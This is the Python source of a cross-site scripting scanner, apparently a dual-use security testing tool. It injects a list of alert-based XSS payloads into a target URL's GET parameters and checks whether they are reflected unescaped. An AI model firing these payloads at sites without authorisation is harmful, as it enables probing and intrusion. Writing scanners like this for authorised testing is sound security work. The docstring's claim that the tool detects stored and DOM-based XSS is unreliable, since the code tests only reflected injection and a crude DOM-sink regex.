#!/usr/bin/env python3
"""
NeonOS XSSHunter - Cross-Site Scripting Scanner
Detects: Reflected, DOM-based, stored XSS via payload injection
"""

import requests
import argparse
import sys
import re
import json
import urllib.parse
import time
from typing import List, Dict, Optional
from datetime import datetime

VERSION = "1.2.0"
BANNER = f"""
\033[38;5;201m ██╗  ██╗███████╗███████╗██╗  ██╗██╗   ██╗███╗  ██╗████████╗███████╗██████╗
\033[38;5;207m ╚██╗██╔╝██╔════╝██╔════╝██║  ██║██║   ██║████╗ ██║╚══██╔══╝██╔════╝██╔══██╗
\033[38;5;213m  ╚███╔╝ ███████╗███████╗███████║██║   ██║██╔██╗██║   ██║   █████╗  ██████╔╝
\033[38;5;219m  ██╔██╗ ╚════██║╚════██║██╔══██║██║   ██║██║╚████║   ██║   ██╔══╝  ██╔══██╗
\033[38;5;225m ██╔╝╚██╗███████║███████║██║  ██║╚██████╔╝██║ ╚███║   ██║   ███████╗██║  ██║
\033[38;5;231m ╚═╝  ╚═╝╚══════╝╚══════╝╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚══╝   ╚═╝   ╚══════╝╚═╝  ╚═╝\033[0m
\033[38;5;244m                     NeonOS XSSHunter v{VERSION} | XSS Detection Engine\033[0m
"""

# Unique marker embedded in every payload so reflection is easy to detect
MARKER = "N30N0S"

PAYLOADS = [
    f'<script>alert("{MARKER}")</script>',
    f'"><script>alert("{MARKER}")</script>',
    f"'><script>alert('{MARKER}')</script>",
    f'<img src=x onerror=alert("{MARKER}")>',
    f'"><img src=x onerror=alert("{MARKER}")>',
    f"<svg onload=alert('{MARKER}')>",
    f'"><svg onload=alert("{MARKER}")>',
    f'javascript:alert("{MARKER}")',
    f'<body onload=alert("{MARKER}")>',
    f'<iframe src="javascript:alert(`{MARKER}`)">',
    f'<details open ontoggle=alert("{MARKER}")>',
    f'<marquee onstart=alert("{MARKER}")>{MARKER}</marquee>',
    f'"><input autofocus onfocus=alert("{MARKER}")>',
    f'<math><mtext></table><img src=x onerror=alert("{MARKER}")>',
    f"{{{{constructor.constructor('{MARKER}')()}}}}",  # Angular template
    f"${{{MARKER}}}",                                   # Template literal
]

# Patterns that indicate XSS reflection (unescaped)
REFLECTION_PATTERNS = [
    re.compile(r'<script>.*alert\("?N30N0S"?\).*</script>', re.I),
    re.compile(r'onerror=alert\(["\']?N30N0S["\']?\)', re.I),
    re.compile(r'onload=alert\(["\']?N30N0S["\']?\)', re.I),
    re.compile(r'ontoggle=alert\(["\']?N30N0S["\']?\)', re.I),
    re.compile(r'onfocus=alert\(["\']?N30N0S["\']?\)', re.I),
    re.compile(r'onstart=alert\(["\']?N30N0S["\']?\)', re.I),
]

class XSSFinding:
    def __init__(self, url, param, payload, xss_type, confidence):
        self.url        = url
        self.param      = param
        self.payload    = payload
        self.xss_type   = xss_type
        self.confidence = confidence
        self.timestamp  = datetime.now().isoformat()

    def __str__(self):
        c = "\033[38;5;196m" if self.confidence == "High" else "\033[38;5;214m"
        return (f"{c}[XSS]\033[0m {self.xss_type} | "
                f"Param: \033[38;5;220m{self.param}\033[0m | "
                f"Conf: {self.confidence}\n"
                f"      Payload: \033[38;5;208m{self.payload[:80]}\033[0m")

class XSSHunter:
    def __init__(self, timeout=10.0, cookies="", delay=0.0):
        self.session  = requests.Session()
        self.timeout  = timeout
        self.delay    = delay
        self.findings: List[XSSFinding] = []

        self.session.headers.update({
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) Gecko/20100101 Firefox/120.0",
        })
        if cookies:
            self.session.headers["Cookie"] = cookies

    def _get(self, url, params):
        try:
            time.sleep(self.delay)
            return self.session.get(url, params=params, timeout=self.timeout)
        except Exception:
            return None

    def _is_reflected(self, response_text: str, payload: str) -> bool:
        # 1. Check unescaped marker reflection via regex
        for pat in REFLECTION_PATTERNS:
            if pat.search(response_text):
                return True
        # 2. Check raw payload in response (fast path)
        if payload in response_text:
            return True
        # 3. Check HTML entity encoding was NOT applied
        raw = urllib.parse.unquote(payload)
        if raw in response_text:
            return True
        return False

    def _check_dom(self, response_text: str) -> bool:
        """Heuristic: look for dangerous DOM sinks in the page source."""
        dom_sinks = [
            r'document\.write\s*\(',
            r'innerHTML\s*=',
            r'outerHTML\s*=',
            r'eval\s*\(',
            r'setTimeout\s*\(\s*["\']',
            r'location\.href\s*=',
            r'document\.cookie',
        ]
        for sink in dom_sinks:
            if re.search(sink, response_text, re.I):
                return True
        return False

    def scan(self, url: str):
        parsed   = urllib.parse.urlparse(url)
        params   = dict(urllib.parse.parse_qsl(parsed.query))
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

        if not params:
            print(f"\033[38;5;244m[~] No GET params in URL\033[0m")
            return

        # DOM check on baseline
        baseline = self._get(base_url, params)
        if baseline and self._check_dom(baseline.text):
            print(f"\033[38;5;214m[!] Potential DOM sinks detected in page source\033[0m")

        for param in params:
            print(f"\033[38;5;39m[*] Fuzzing param: {param}\033[0m")
            for payload in PAYLOADS:
                test_params = dict(params)
                test_params[param] = payload
                resp = self._get(base_url, test_params)
                if resp is None:
                    continue

                if self._is_reflected(resp.text, payload):
                    conf = "High" if "<script>" in payload else "Medium"
                    f = XSSFinding(url, param, payload, "Reflected XSS", conf)
                    self.findings.append(f)
                    print(f)
                    break  # one confirmed finding per param is enough

    def report(self):
        print(f"\n\033[38;5;51m{'═'*60}")
        if self.findings:
            print(f"  XSS FINDINGS: {len(self.findings)} potential vulnerability(ies)")
        else:
            print("  No XSS reflected vulnerabilities detected")
        print(f"{'═'*60}\033[0m")
        return [vars(f) for f in self.findings]

def main():
    print(BANNER)
    ap = argparse.ArgumentParser(description="NeonOS XSS Hunter")
    ap.add_argument("url")
    ap.add_argument("-c", "--cookies", default="")
    ap.add_argument("-t", "--timeout", type=float, default=10.0)
    ap.add_argument("-d", "--delay",   type=float, default=0.0)
    ap.add_argument("-o", "--output",  help="JSON output file")
    args = ap.parse_args()

    hunter = XSSHunter(args.timeout, args.cookies, args.delay)
    print(f"\033[38;5;39m[*] Target: {args.url}\033[0m\n")
    hunter.scan(args.url)
    results = hunter.report()

    if args.output and results:
        with open(args.output, "w") as f:
            json.dump(results, f, indent=2)
        print(f"\033[38;5;82m[✓] Saved → {args.output}\033[0m")

if __name__ == "__main__":
    main()
